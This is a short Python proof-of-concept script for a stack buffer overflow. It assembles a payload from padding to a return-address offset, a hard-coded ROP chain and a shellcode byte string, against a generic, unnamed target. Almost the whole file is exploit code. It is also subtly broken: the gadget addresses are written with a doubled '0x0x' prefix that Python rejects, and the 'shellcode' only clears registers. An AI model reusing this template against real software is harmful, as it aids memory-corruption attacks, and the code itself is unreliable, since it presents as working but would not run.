#!/usr/bin/env python3

import struct
import socket
import sys

class StackBufferOverflowExploit:
    def __init__(self, target_app="unknown",
                 vulnerable_function="vulnerable_func",
                 buffer_size=256,
                 offset_to_ret=264):
        self.target_app = target_app
        self.vulnerable_function = vulnerable_function
        self.buffer_size = buffer_size
        self.offset_to_ret = offset_to_ret

    def generate_payload(self, shell_code):
        padding = b"A" * self.offset_to_ret
        rop_chain = self._build_rop_chain()
        payload = padding + rop_chain + shell_code
        return payload

    def _build_rop_chain(self):
        gadgets = [
            0x0x400123,
            0x0x400125,
            0x0x400127,
        ]
        return b"".join(struct.pack("<Q", g) for g in gadgets)

    def exploit(self, target_input):
        print(f"[*] Targeting: {self.target_app}")
        print(f"[*] Vulnerable function: {self.vulnerable_function}")
        print(f"[*] Buffer size: {self.buffer_size}")
        print(f"[*] Offset to return address: {self.offset_to_ret}")

        payload = self.generate_payload(target_input)
        print(f"[*] Generated payload: {len(payload)} bytes")
        return payload

if __name__ == "__main__":
    exploit = StackBufferOverflowExploit()
    shell_code = b"\x48\x31\xc9\x48\x31\xd2\x48\x31\xf6\x48\x31\xff"
    payload = exploit.exploit(shell_code)
    print(f"[+] PoC complete. Payload ready for testing.")
